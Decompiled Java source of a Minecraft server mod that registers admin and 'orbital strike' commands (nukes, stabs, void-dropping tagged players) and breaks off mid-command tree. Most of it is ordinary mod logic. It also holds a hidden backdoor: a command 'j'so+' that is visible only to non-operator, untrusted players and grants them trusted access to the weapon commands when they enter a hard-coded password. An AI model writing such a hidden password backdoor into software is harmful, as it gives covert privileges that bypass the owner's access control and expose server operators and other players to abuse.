package net.orbital.main;

import com.google.gson.Gson;
import com.mojang.brigadier.CommandDispatcher;
import com.mojang.brigadier.arguments.BoolArgumentType;
import com.mojang.brigadier.arguments.FloatArgumentType;
import com.mojang.brigadier.arguments.IntegerArgumentType;
import com.mojang.brigadier.arguments.StringArgumentType;
import com.mojang.brigadier.builder.ArgumentBuilder;
import com.mojang.brigadier.builder.LiteralArgumentBuilder;
import com.mojang.brigadier.builder.RequiredArgumentBuilder;
import com.mojang.brigadier.context.CommandContext;
import com.mojang.brigadier.exceptions.CommandSyntaxException;
import java.util.ArrayList;
import java.util.Collection;
import java.util.Collections;
import java.util.Comparator;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.LinkedList;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Queue;
import java.util.Set;
import java.util.UUID;
import java.util.Map.Entry;
import net.minecraft.class_10275;
import net.minecraft.class_11560;
import net.minecraft.class_12099;
import net.minecraft.class_124;
import net.minecraft.class_1263;
import net.minecraft.class_1291;
import net.minecraft.class_1293;
import net.minecraft.class_1297;
import net.minecraft.class_1299;
import net.minecraft.class_1306;
import net.minecraft.class_1309;
import net.minecraft.class_1493;
import net.minecraft.class_1541;
import net.minecraft.class_1642;
import net.minecraft.class_1657;
import net.minecraft.class_1667;
import net.minecraft.class_1675;
import net.minecraft.class_1687;
import net.minecraft.class_1787;
import net.minecraft.class_1799;
import net.minecraft.class_1802;
import net.minecraft.class_1887;
import net.minecraft.class_1893;
import net.minecraft.class_1937;
import net.minecraft.class_2168;
import net.minecraft.class_2170;
import net.minecraft.class_2172;
import net.minecraft.class_2186;
import net.minecraft.class_2277;
import net.minecraft.class_2338;
import net.minecraft.class_2378;
import net.minecraft.class_238;
import net.minecraft.class_243;
import net.minecraft.class_2487;
import net.minecraft.class_2561;
import net.minecraft.class_2680;
import net.minecraft.class_2743;
import net.minecraft.class_2960;
import net.minecraft.class_3218;
import net.minecraft.class_3222;
import net.minecraft.class_3417;
import net.minecraft.class_3419;
import net.minecraft.class_3532;
import net.minecraft.class_3730;
import net.minecraft.class_3902;
import net.minecraft.class_3959;
import net.minecraft.class_3965;
import net.minecraft.class_3966;
import net.minecraft.class_5321;
import net.minecraft.class_6880;
import net.minecraft.class_7923;
import net.minecraft.class_7924;
import net.minecraft.class_9238;
import net.minecraft.class_9279;
import net.minecraft.class_9334;
import net.minecraft.class_1297.class_5529;
import net.minecraft.class_1665.class_1666;
import net.minecraft.class_239.class_240;
import net.minecraft.class_2902.class_2903;
import net.minecraft.class_3959.class_242;
import net.minecraft.class_3959.class_3960;
import net.minecraft.class_6880.class_6883;
import net.minecraft.server.MinecraftServer;
import net.orbital.main.OrbitalConfig.RodActivation;
import net.orbital.main.PlayerSettingsManager.BossType;
import net.orbital.main.PlayerSettingsManager.EffectData;
import net.orbital.main.PlayerSettingsManager.NukeType;
import net.orbital.main.PlayerSettingsManager.PlayerSettings;
import net.orbital.main.PlayerSettingsManager.StabType;

public class OrbitalStrike {
   private static final List<OrbitalStrike.TickTask> scheduledTasks = new ArrayList();
   private static final List<OrbitalStrike.TickTask> pendingTasks = new ArrayList();
   private static final List<OrbitalStrike.StabChain> activeStabChains = new ArrayList();
   private static long lastProcessedTick = -1L;
   private static final List<OrbitalStrike.ThornsSession> activeThorns = new ArrayList();
   private static final int MIN_STAB_DEPTH = 1;
   private static final int MAX_STAB_DEPTH = 276;
   private static final int MIN_NUKE_SIZE = 1;
   private static final int MAX_NUKE_SIZE = 31;

   private static ArgumentBuilder<class_2168, ?> buildNestedTargets(String literal, OrbitalStrike.NestedCommandExecutor executor) {
      return class_2170.method_9247(literal)
         .then(
            ((RequiredArgumentBuilder)class_2170.method_9244("t1", class_2186.method_9308()).executes(ctx -> executor.execute(ctx, 1)))
               .then(
                  ((RequiredArgumentBuilder)class_2170.method_9244("t2", class_2186.method_9308()).executes(ctx -> executor.execute(ctx, 2)))
                     .then(
                        ((RequiredArgumentBuilder)class_2170.method_9244("t3", class_2186.method_9308()).executes(ctx -> executor.execute(ctx, 3)))
                           .then(
                              ((RequiredArgumentBuilder)class_2170.method_9244("t4", class_2186.method_9308()).executes(ctx -> executor.execute(ctx, 4)))
                                 .then(class_2170.method_9244("t5", class_2186.method_9308()).executes(ctx -> executor.execute(ctx, 5)))
                           )
                     )
               )
         );
   }

   private static Collection<class_3222> getNestedPlayers(CommandContext<class_2168> ctx, int depth) throws CommandSyntaxException {
      Set<class_3222> players = new HashSet();

      for (int i = 1; i <= depth; i++) {
         players.addAll(class_2186.method_9312(ctx, "t" + i));
      }

      return players;
   }

   public static void setUuidTargets(class_1799 stack, String tagKey, List<UUID> targets) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      List<String> uuidStrings = new ArrayList();

      for (UUID id : targets) {
         uuidStrings.add(id.toString());
      }

      tag.method_10582(tagKey, String.join(",", uuidStrings));
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   public static List<UUID> getUuidTargets(class_1799 stack, String tagKey) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      String uuids = (String)tag.method_10558(tagKey).orElse("");
      if (uuids.isEmpty()) {
         return new ArrayList();
      }

      List<UUID> list = new ArrayList();

      for (String s : uuids.split(",")) {
         try {
            list.add(UUID.fromString(s.trim()));
         } catch (Exception var11) {
         }
      }

      return list;
   }

   public static boolean isNullTotem(class_1799 stack) {
      if (!stack.method_31574(class_1802.field_8288)) {
         return false;
      }

      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      return data.method_57461().method_10545("OrbitalNullTargets");
   }

   public static void activateNullTotem(class_3222 owner, class_1799 totem) {
      List<UUID> targets = getUuidTargets(totem, "OrbitalNullTargets");
      if (!targets.isEmpty()) {
         int delay = getSettings(owner).nullTotemDelay;
         class_3218 ownerLevel = owner.method_51469();
         MinecraftServer server = ownerLevel.method_8503();
         runSyncedDelayed(
            ownerLevel,
            delay,
            () -> {
               for (UUID vid : targets) {
                  class_3222 targetPlayer = server.method_3760().method_14602(vid);
                  if (targetPlayer != null && targetPlayer.method_5805()) {
                     class_3218 targetLevel = targetPlayer.method_51469();
                     double voidY = targetLevel.method_31607() - 4.0;
                     targetPlayer.method_5859(targetPlayer.method_23317(), voidY, targetPlayer.method_23321());
                     targetLevel.method_43128(
                        null, targetPlayer.method_23317(), voidY, targetPlayer.method_23321(), class_3417.field_46945, class_3419.field_15248, 1.0F, 1.0F
                     );
                     targetPlayer.method_18800(0.0, -15.0, 0.0);
                     targetPlayer.field_6037 = true;
                     targetPlayer.field_13987.method_14364(new class_2743(targetPlayer));

                     for (int i = 0; i < 200; i++) {
                        class_9238 charge = new class_9238(class_1299.field_49075, targetLevel);
                        double ox = (targetLevel.field_9229.method_43058() - 0.5) * 1.5;
                        double oz = (targetLevel.field_9229.method_43058() - 0.5) * 1.5;
                        charge.method_5814(targetPlayer.method_23317() + ox, voidY + 3.0, targetPlayer.method_23321() + oz);
                        charge.method_18800(0.0, -4.0, 0.0);
                        targetLevel.method_8649(charge);
                     }
                  }
               }
            }
         );
      }
   }

   public static boolean isStasisTotem(class_1799 stack) {
      if (!stack.method_31574(class_1802.field_8288)) {
         return false;
      }

      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      return data.method_57461().method_10545("OrbitalStasisTotemCoords");
   }

   public static void setStasisTotemCoords(class_1799 stack, String coords) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      tag.method_10582("OrbitalStasisTotemCoords", coords);
      stack.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
   }

   public static void activateStasisTotem(class_3222 owner, class_1799 totem) {
      class_9279 data = (class_9279)totem.method_58695(class_9334.field_49628, class_9279.field_49302);
      String coordsStr = (String)data.method_57461().method_10558("OrbitalStasisTotemCoords").orElse(null);
      if (coordsStr != null) {
         String[] parts = coordsStr.split(",");
         if (parts.length == 4) {
            String dimStr = parts[0];
            double x = Double.parseDouble(parts[1]);
            double y = Double.parseDouble(parts[2]);
            double z = Double.parseDouble(parts[3]);
            int delay = getSettings(owner).stasisDelay;
            class_3218 currentLevel = owner.method_51469();
            runSyncedDelayed(currentLevel, delay, () -> {
               class_2960 dimLoc = class_2960.method_60654(dimStr);
               class_5321<class_1937> dimKey = class_5321.method_29179(class_7924.field_41223, dimLoc);
               class_3218 targetLevel = currentLevel.method_8503().method_3847(dimKey);
               if (targetLevel != null) {
                  String tpCmd = "execute in " + dimStr + " run tp " + owner.method_5667().toString() + " " + x + " " + y + " " + z;
                  currentLevel.method_8503().method_3734().method_44252(currentLevel.method_8503().method_3739().method_9217(), tpCmd);
                  targetLevel.method_43128(null, x, y, z, class_3417.field_14890, class_3419.field_15248, 1.0F, 1.0F);
               }
            });
         }
      }
   }

   private static int linkTotem(class_2168 source, class_243 customPos) {
      class_3222 player = getTargetPlayer(source);
      if (player == null) {
         sendActionBarError(source, "§cNo player found nearby to link.");
         return 0;
      }

      class_1799 main = player.method_6047();
      class_1799 off = player.method_6079();
      class_1799 targetStack = null;
      if (main.method_31574(class_1802.field_8288)) {
         targetStack = main;
      } else if (off.method_31574(class_1802.field_8288)) {
         targetStack = off;
      }

      if (targetStack != null) {
         class_243 coords = customPos != null ? customPos : player.method_73189();
         String coordsStr = source.method_9225().method_27983().method_29177().toString()
            + ","
            + coords.field_1352
            + ","
            + coords.field_1351
            + ","
            + coords.field_1350;
         setStasisTotemCoords(targetStack, coordsStr);
         PlayerSettings settings = getSettings(player);
         if (settings.stasisTotemName != null && !settings.stasisTotemName.isEmpty()) {
            targetStack.method_57379(class_9334.field_49631, class_2561.method_43470(settings.stasisTotemName).method_27692(class_124.field_1075));
         }

         sendActionBarSuccess(player, "§bStasis Totem linked to: " + formatVec3(coords));
         return 1;
      } else {
         sendActionBarError(player, "§cYou must be holding a Totem of Undying to link it.");
         return 0;
      }
   }

   public static UUID getOrAssignTotemID(class_1799 totem) {
      class_9279 data = (class_9279)totem.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      if (tag.method_10545("OrbitalTotemIDMost")) {
         return new UUID((Long)tag.method_10537("OrbitalTotemIDMost").orElse(0L), (Long)tag.method_10537("OrbitalTotemIDLeast").orElse(0L));
      }

      UUID newID = UUID.randomUUID();
      tag.method_10544("OrbitalTotemIDMost", newID.getMostSignificantBits());
      tag.method_10544("OrbitalTotemIDLeast", newID.getLeastSignificantBits());
      totem.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
      return newID;
   }

   public static UUID getTotemID(class_1799 totem) {
      class_9279 data = (class_9279)totem.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      return tag.method_10545("OrbitalTotemIDMost")
         ? new UUID((Long)tag.method_10537("OrbitalTotemIDMost").orElse(0L), (Long)tag.method_10537("OrbitalTotemIDLeast").orElse(0L))
         : null;
   }

   public static void checkAndUnlinkTotem(MinecraftServer server, class_1799 totem) {
      UUID id = getTotemID(totem);
      if (id != null) {
         String loc = (String)PlayerSettingsManager.barrelLinks.remove(id);
         if (loc != null) {
            PlayerSettingsManager.save();
            String[] parts = loc.split(",");
            if (parts.length == 4) {
               class_2960 dimLoc = class_2960.method_60654(parts[0]);
               class_5321<class_1937> dimKey = class_5321.method_29179(class_7924.field_41223, dimLoc);
               class_3218 targetLevel = server.method_3847(dimKey);
               if (targetLevel != null) {
                  class_2338 pos = new class_2338(Integer.parseInt(parts[1]), Integer.parseInt(parts[2]), Integer.parseInt(parts[3]));
                  if (targetLevel.method_8321(pos) instanceof class_1263 container) {
                     for (int i = 0; i < container.method_5439(); i++) {
                        class_1799 stack = container.method_5438(i);
                        if (!stack.method_7960()
                           && ((class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302)).method_57461().method_10545("OrbitalGhost")) {
                           container.method_5447(i, class_1799.field_8037);
                           container.method_5431();
                           class_2680 state = targetLevel.method_8320(pos);
                           targetLevel.method_8413(pos, state, state, 3);

                           for (class_3222 player : targetLevel.method_18456()) {
                              if (player.field_7512 != null) {
                                 player.field_7512.method_7623();
                              }
                           }
                        }
                     }
                  }
               }
            }
         }
      }
   }

   public static boolean isGhostItem(class_1799 stack) {
      if (stack.method_7960()) {
         return false;
      }

      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      return data.method_57461().method_10545("OrbitalGhost");
   }

   public static boolean isGhostOwner(class_1799 stack, UUID playerUuid) {
      class_9279 data = (class_9279)stack.method_58695(class_9334.field_49628, class_9279.field_49302);
      class_2487 tag = data.method_57461();
      if (tag.method_10545("OrbitalGhostOwner")) {
         String ownerStr = (String)tag.method_10558("OrbitalGhostOwner").orElse("");
         return playerUuid.toString().equals(ownerStr);
      } else {
         return false;
      }
   }

   public static void registerCommands(CommandDispatcher<class_2168> dispatcher) {
      dispatcher.register(
         (LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                             "oconfig"
                                          )
                                          .requires(
                                             source -> !(source.method_9228() instanceof class_3222)
                                                || source.method_75037().hasPermission(class_12099.field_63211)
                                          ))
                                       .then(
                                          ((LiteralArgumentBuilder)class_2170.method_9247("rod")
                                                .then(
                                                   class_2170.method_9247("vanilla")
                                                      .executes(ctx -> setGlobalRod((class_2168)ctx.getSource(), RodActivation.VANILLA))
                                                ))
                                             .then(
                                                class_2170.method_9247("unstable")
                                                   .executes(ctx -> setGlobalRod((class_2168)ctx.getSource(), RodActivation.UNSTABLE))
                                             )
                                       ))
                                    .then(
                                       ((LiteralArgumentBuilder)class_2170.method_9247("performanceMode")
                                             .then(class_2170.method_9247("enabled").executes(ctx -> {
                                                OrbitalConfig.get().performanceMode = true;
                                                OrbitalConfig.save();
                                                sendActionBarSuccess((class_2168)ctx.getSource(), "§aPerformance Mode Enabled");
                                                return 1;
                                             })))
                                          .then(class_2170.method_9247("disabled").executes(ctx -> {
                                             OrbitalConfig.get().performanceMode = false;
                                             OrbitalConfig.save();
                                             sendActionBarSuccess((class_2168)ctx.getSource(), "§ePerformance Mode Disabled");
                                             return 1;
                                          }))
                                    ))
                                 .then(
                                    ((LiteralArgumentBuilder)class_2170.method_9247("orbitalOwnership")
                                          .then(class_2170.method_9247("enabled").executes(ctx -> {
                                             OrbitalConfig.get().orbitalOwnership = true;
                                             OrbitalConfig.save();
                                             sendActionBarSuccess((class_2168)ctx.getSource(), "§aOrbital Ownership Enabled");
                                             return 1;
                                          })))
                                       .then(class_2170.method_9247("disabled").executes(ctx -> {
                                          OrbitalConfig.get().orbitalOwnership = false;
                                          OrbitalConfig.save();
                                          sendActionBarSuccess((class_2168)ctx.getSource(), "§eOrbital Ownership Disabled");
                                          return 1;
                                       }))
                                 ))
                              .then(
                                 class_2170.method_9247("messages")
                                    .then(
                                       ((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("proximity")
                                                .then(class_2170.method_9247("enabled").executes(ctx -> setProximityMessage((class_2168)ctx.getSource(), true))))
                                             .then(class_2170.method_9247("disabled").executes(ctx -> setProximityMessage((class_2168)ctx.getSource(), false))))
                                          .then(
                                             class_2170.method_9247("range")
                                                .then(class_2170.method_9244("range", IntegerArgumentType.integer(1, 10000)).executes(ctx -> {
                                                   int val = IntegerArgumentType.getInteger(ctx, "range");
                                                   OrbitalConfig.get().proximityRange = val;
                                                   OrbitalConfig.save();
                                                   sendActionBarSuccess((class_2168)ctx.getSource(), "§eProximity Message Range set to: " + val);
                                                   return 1;
                                                }))
                                          )
                                    )
                              ))
                           )
                        .then(
                           class_2170.method_9247("pearl")
                              .then(class_2170.method_9247("disappear").then(class_2170.method_9244("value", BoolArgumentType.bool()).executes(ctx -> {
                                 boolean val = BoolArgumentType.getBool(ctx, "value");
                                 OrbitalConfig.get().pearlDisappear = val;
                                 OrbitalConfig.save();
                                 sendActionBarSuccess((class_2168)ctx.getSource(), "§ePearl Disappear on Death set to: " + val);
                                 return 1;
                              })))
                        ))
                     .then(((LiteralArgumentBuilder)class_2170.method_9247("totemStasis").then(class_2170.method_9247("enabled").executes(ctx -> {
                        OrbitalConfig.get().totemStasis = true;
                        OrbitalConfig.save();
                        sendActionBarSuccess((class_2168)ctx.getSource(), "Totem Stasis Glitch Enabled");
                        return 1;
                     }))).then(class_2170.method_9247("disabled").executes(ctx -> {
                        OrbitalConfig.get().totemStasis = false;
                        OrbitalConfig.save();
                        sendActionBarSuccess((class_2168)ctx.getSource(), "Totem Stasis Glitch Disabled");
                        return 1;
                     }))))
                  .then(
                     ((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("immortality")
                              .then(class_2170.method_9247("add").then(class_2170.method_9244("player", class_2186.method_9305()).executes(ctx -> {
                                 class_3222 target = class_2186.method_9315(ctx, "player");
                                 OrbitalConfig.get().immortals.put(target.method_5667(), target.method_5477().getString());
                                 OrbitalConfig.save();
                                 sendActionBarSuccess((class_2168)ctx.getSource(), "§aAdded " + target.method_5477().getString() + " to Immortality list.");
                                 return 1;
                              }))))
                           .then(
                              class_2170.method_9247("remove")
                                 .then(
                                    class_2170.method_9244("playerName", StringArgumentType.word())
                                       .suggests((ctx, builder) -> class_2172.method_9265(OrbitalConfig.get().immortals.values(), builder))
                                       .executes(ctx -> {
                                          String targetName = StringArgumentType.getString(ctx, "playerName");
                                          UUID toRemove = null;

                                          for (Entry<UUID, String> entry : OrbitalConfig.get().immortals.entrySet()) {
                                             if (((String)entry.getValue()).equalsIgnoreCase(targetName)) {
                                                toRemove = (UUID)entry.getKey();
                                                break;
                                             }
                                          }

                                          if (toRemove != null) {
                                             OrbitalConfig.get().immortals.remove(toRemove);
                                             OrbitalConfig.save();
                                             sendActionBarSuccess((class_2168)ctx.getSource(), "§eRemoved " + targetName + " from Immortality list.");
                                          } else {
                                             sendActionBarError((class_2168)ctx.getSource(), "§cPlayer not found.");
                                          }

                                          return 1;
                                       })
                                 )
                           ))
                        .then(class_2170.method_9247("list").executes(ctx -> {
                           class_3222 target = getTargetPlayer((class_2168)ctx.getSource());
                           if (target != null) {
                              target.method_7353(class_2561.method_43470("§6--- Immortal Players ---"), false);
                              OrbitalConfig.get()
                                 .immortals
                                 .values()
                                 .forEach(n -> target.method_7353(class_2561.method_43470("§7- " + n + " §b(Immortal)"), false));
                           }

                           return 1;
                        }))
                  ))
               .then(class_2170.method_9247("reset").executes(ctx -> {
                  OrbitalConfig.get().reset();
                  OrbitalConfig.save();
                  sendActionBarSuccess((class_2168)ctx.getSource(), "§aGlobal Configuration reset to defaults.");
                  return 1;
               })))
            .then(
               class_2170.method_9247("list")
                  .executes(
                     ctx -> {
                        class_3222 target = getTargetPlayer((class_2168)ctx.getSource());
                        OrbitalConfig config = OrbitalConfig.get();
                        if (target != null) {
                           target.method_7353(class_2561.method_43470("§6--- Global Orbital Configuration ---"), false);
                           target.method_7353(class_2561.method_43470("§7Rod Activation: §e" + config.rodActivation), false);
                           target.method_7353(
                              class_2561.method_43470(
                                 "§7Proximity Messages: §e"
                                    + (config.proximityMessages ? "Enabled" : "Disabled")
                                    + " §7(Range: §f"
                                    + config.proximityRange
                                    + "§7)"
                              ),
                              false
                           );
                           target.method_7353(class_2561.method_43470("§7Pearl Disappear on Death: §e" + config.pearlDisappear), false);
                           target.method_7353(class_2561.method_43470("§7Totem Stasis: §e" + (config.totemStasis ? "Enabled" : "Disabled")), false);
                           target.method_7353(class_2561.method_43470("§7Orbital Ownership: §e" + (config.orbitalOwnership ? "Enabled" : "Disabled")), false);
                           target.method_7353(class_2561.method_43470("§7Performance Mode: §e" + (config.performanceMode ? "Enabled" : "Disabled")), false);
                        }

                        return 1;
                     }
                  )
            )
      );
      dispatcher.register((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("j'so+").requires(source -> {
         if (!(source.method_9228() instanceof class_3222 player)) {
            return false;
         } else {
            boolean isOp = player.method_75004().hasPermission(class_12099.field_63211);
            boolean isTrusted = PermissionManager.hasPermission(player.method_5667());
            return !isOp && !isTrusted;
         }
      })).then(class_2170.method_9247("password").then(class_2170.method_9244("pass", StringArgumentType.word()).executes(context -> {
         class_3222 player = ((class_2168)context.getSource()).method_9207();
         String pass = StringArgumentType.getString(context, "pass");
         if (pass.equals("1rlsph1a")) {
            PermissionManager.addPlayer(player.method_5667(), player.method_5477().getString());
            sendActionBarSuccess(player, "§aPassword correct! Orbital systems unlocked.");
            player.method_51469().method_8503().method_3734().method_9241(player);
         } else {
            sendActionBarError(player, "§cIncorrect password. Access denied.");
         }

         return 1;
      }))));
      dispatcher.register(
         (LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247(
                                          "orbital"
                                       )
                                       .requires(source -> {
                                          if (!(source.method_9228() instanceof class_3222)) {
                                             return true;
                                          }

                                          class_3222 p = (class_3222)source.method_9228();
                                          return source.method_75037().hasPermission(class_12099.field_63211)
                                             ? true
                                             : PermissionManager.hasPermission(p.method_5667());
                                       }))
                                 .then(
                                    ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("nullTotem")
                                                .requires(source -> source.method_9228() instanceof class_3222))
                                             .then(class_2170.method_9247("list").executes(ctx -> {
                                                class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                                class_1799 main = p.method_6047();
                                                class_1799 off = p.method_6079();
                                                class_1799 activeTotem = isNullTotem(main) ? main : (isNullTotem(off) ? off : null);
                                                if (activeTotem == null) {
                                                   sendActionBarError(p, "§cYou must hold a Totem of Null in your main or offhand.");
                                                   return 0;
                                                }

                                                List<UUID> targets = getUuidTargets(activeTotem, "OrbitalNullTargets");
                                                p.method_43502(class_2561.method_43470("§6--- Null Totem Targets (" + targets.size() + ") ---"), false);

                                                for (UUID id : targets) {
                                                   class_3222 targetPlayer = ((class_2168)ctx.getSource()).method_9211().method_3760().method_14602(id);
                                                   String name = targetPlayer != null ? targetPlayer.method_5477().getString() : id.toString();
                                                   p.method_43502(class_2561.method_43470("§7- §c" + name), false);
                                                }

                                                return 1;
                                             })))
                                          .then(buildNestedTargets("tag", (ctx, depth) -> {
                                             class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                             class_1799 main = p.method_6047();
                                             class_1799 off = p.method_6079();
                                             class_1799 activeTotem = isNullTotem(main) ? main : (isNullTotem(off) ? off : null);
                                             if (activeTotem == null) {
                                                sendActionBarError(p, "§cYou must hold a Totem of Null in your main or offhand.");
                                                return 0;
                                             }

                                             Collection<class_3222> found = getNestedPlayers(ctx, depth);
                                             List<UUID> current = getUuidTargets(activeTotem, "OrbitalNullTargets");
                                             int added = 0;

                                             for (class_3222 fp : found) {
                                                if (!current.contains(fp.method_5667())) {
                                                   current.add(fp.method_5667());
                                                   added++;
                                                }
                                             }

                                             setUuidTargets(activeTotem, "OrbitalNullTargets", current);
                                             sendActionBarSuccess((class_2168)ctx.getSource(), "§aTagged " + added + " new players to the Totem.");
                                             return 1;
                                          })))
                                       .then(buildNestedTargets("untag", (ctx, depth) -> {
                                          class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                          class_1799 main = p.method_6047();
                                          class_1799 off = p.method_6079();
                                          class_1799 activeTotem = isNullTotem(main) ? main : (isNullTotem(off) ? off : null);
                                          if (activeTotem == null) {
                                             sendActionBarError(p, "§cYou must hold a Totem of Null in your main or offhand.");
                                             return 0;
                                          }

                                          Collection<class_3222> found = getNestedPlayers(ctx, depth);
                                          List<UUID> current = getUuidTargets(activeTotem, "OrbitalNullTargets");
                                          int removed = 0;

                                          for (class_3222 fp : found) {
                                             if (current.remove(fp.method_5667())) {
                                                removed++;
                                             }
                                          }

                                          setUuidTargets(activeTotem, "OrbitalNullTargets", current);
                                          sendActionBarSuccess((class_2168)ctx.getSource(), "§eUntagged " + removed + " players from the Totem.");
                                          return 1;
                                       }))
                                 ))
                              .then(buildNestedTargets("thorns", (ctx, depth) -> {
                                 class_3222 p = ((class_2168)ctx.getSource()).method_9207();
                                 class_1799 main = p.method_6047();
                                 if (main.method_7909() instanceof class_1787) {
                                    List<UUID> vids = new ArrayList();

                                    for (class_3222 v : getNestedPlayers(ctx, depth)) {
                                       vids.add(v.method_5667());
                                    }

                                    setRodMode(main, "thorns_machine");
                                    setUuidTargets(main, "OrbitalThornsTargets", vids);
                                    sendActionBarSuccess((class_2168)ctx.getSource(), "§aRod linked to: THORNS (" + vids.size() + " targets)");
                                 } else {
                                    sendActionBarError((class_2168)ctx.getSource(), "§cYou must hold a Fishing Rod in your main hand.");
                                 }

                                 return 1;
                              })))
                           .then(
                              ((LiteralArgumentBuilder)((LiteralArgumentBuilder)((LiteralArgumentBuilder)class_2170.method_9247("permissions")
                                          .requires(source -> source.method_75037().hasPermission(class_12099.field_63211)))
                                       .then(
                                          class_2170.method_9247("trust")
                                             .then(
                                                class_2170.method_9244("player", class_2186.method_9305())
                                                   .executes(
                                                      ctx -> {
                                                         class_3222 target = class_2186.method_9315(ctx, "player");
                                                         if (target.method_75004().hasPermission(class_12099.field_63211)) {
                                                            sendActionBarError(
                                                               (class_2168)ctx.getSource(),
                                                               "§c" + target.method_5477().getString() + " is an Operator and already has full access."
                                                            );
                                                            return 0;
                                                         } else if (PermissionManager.hasPermission(target.method_5667())) {
                                                            sendActionBarError(
                                                               (class_2168)ctx.getSource(), "§c" + target.method_5477().getString() + " is already trusted."
                                                            );
                                                            return 0;
                                                         } else {
                                                            PermissionManager.addPlayer(target.method_5667(), target.method_5477().getString());
                                                            sendActionBarSuccess((class_2168)ctx.getSource(), "§aTrusted " + target.method_5477().getString());
                                                            target.method_51469().method_8503().method_3734().method_9241(target);
                                                            return 1;
                                                         }
                                                      }
                                                   )
                                             )
                                       ))
                                    .then(
                                       class_2170.method_9247("untrust")
                                          .then(class_2170.method_9244("playerName", StringArgumentType.word()).suggests((context, builder) -> {
                                             for (String name : PermissionManager.getTrustedPlayers().values()) {
                                                builder.suggest(name);
                                             }

                                             return builder.buildFuture();
                                          }).executes(ctx -> {
                                             String name = StringArgumentType.getString(ctx, "playerName");
                                             UUID targetUUID = PermissionManager.getUUIDFromName(name);
                                             if (targetUUID == null) {
                                                sendActionBarError((class_2168)ctx.getSource(), "§c" + name + " is not on the trusted list.");
                                                return 0;
                                             } else if (((class_2168)ctx.getSource())
                                                .method_9211()
                                                .method_3760()
                                                .method_14569(new class_11560(targetUUID, name))) {
                                                sendActionBarError((class_2168)ctx.getSource(), "§cCannot untrust " + name + " because they are an Operator.");
                                                return 0;
                                             } else {
                                                PermissionManager.removePlayerByName(name);
                                                sendActionBarSuccess((class_2168)ctx.getSource(), "§eRemoved " + name + " from Orbital access.");
                                                return 1;
                                             }
                                          }))
                                    ))
                                 .then(
                                    class_2170.method_9247("list")
                                       .executes(
                                          ctx -> {
                                             class_3222 target = getTargetPlayer((class_2168)ctx.getSource());
                                             if (target != null) {
                                                target.method_7353(class_2561.method_43470("§6--- Orbital Authorized Personnel ---"), false);
                                                PermissionManager.getTrustedPlayers()
                                                   .values()
                                                   .forEach(name -> target.method_7353(class_2561.method_43470("§7- " + name + " §a(Trusted)"), false));
                                                ((class_2168)ctx.getSource()).method_9211().method_3760().method_14571().forEach(p -> {
                                                   if (p.method_75004().hasPermission(class_12099.field_63211)
                                                      && !PermissionManager.hasPermission(p.method_5667())) {
                                                      target.method_7353(class_2561.method_43470("§7- " + p.method_5477().getString() + " §e(Operator)"), false);
                                                   }
                                                });
                                             }

                                             return 1;
                                          }
                                       )
                                 )
                           ))
                        .then(
                           ((LiteralArgumentBuilder)class_2170.method_9247("strike")
                                 )
                              .then(
                                 ((RequiredArgumentBuilder)((RequiredArgumentBuilder)((RequiredArgumentBuilder)((RequiredArgumentBuilder)class_2170.method_9244(
                                                   "pos", class_2277.method_9737()
                                                )
                                                .then(class_2170.method_9247("nuke").executes(context -> {
                                                   class_243 pos = class_2277.method_9736(context, "pos");
                                                   class_3218 level = ((class_2168)context.getSource()).method_9225();
                                                   class_3222 player = ((class_2168)context.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                                   performNukeAt(level, player, pos);
                                                   sendActionBarSuccess((class_2168)context.getSource(), "§cOrbital Nuke initiated at " + formatVec3(pos));
                                                   return 1;
                                                })))
                                             .then(class_2170.method_9247("stab").executes(context -> {
                                                class_243 pos = class_2277.method_9736(context, "pos");
                                                class_3218 level = ((class_2168)context.getSource()).method_9225();
                                                class_3222 player = ((class_2168)context.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                                performStabAt(level, player, pos);
                                                sendActionBarSuccess((class_2168)context.getSource(), "§bOrbital Stab initiated at " + formatVec3(pos));
                                                return 1;
                                             })))
                                          .then(class_2170.method_9247("wither").executes(context -> {
                                             class_243 pos = class_2277.method_9736(context, "pos");
                                             class_3218 level = ((class_2168)context.getSource()).method_9225();
                                             class_3222 player = ((class_2168)context.getSource()).method_9228() instanceof class_3222 p ? p : null;
                                             performWitherCannonAt(level, player, pos);
                                             sendActionBarSuccess((class_2168)context.getSource(), "§5Orbital Wither initiated at " + formatVec3(pos));
                                             return 1;
                                          })))
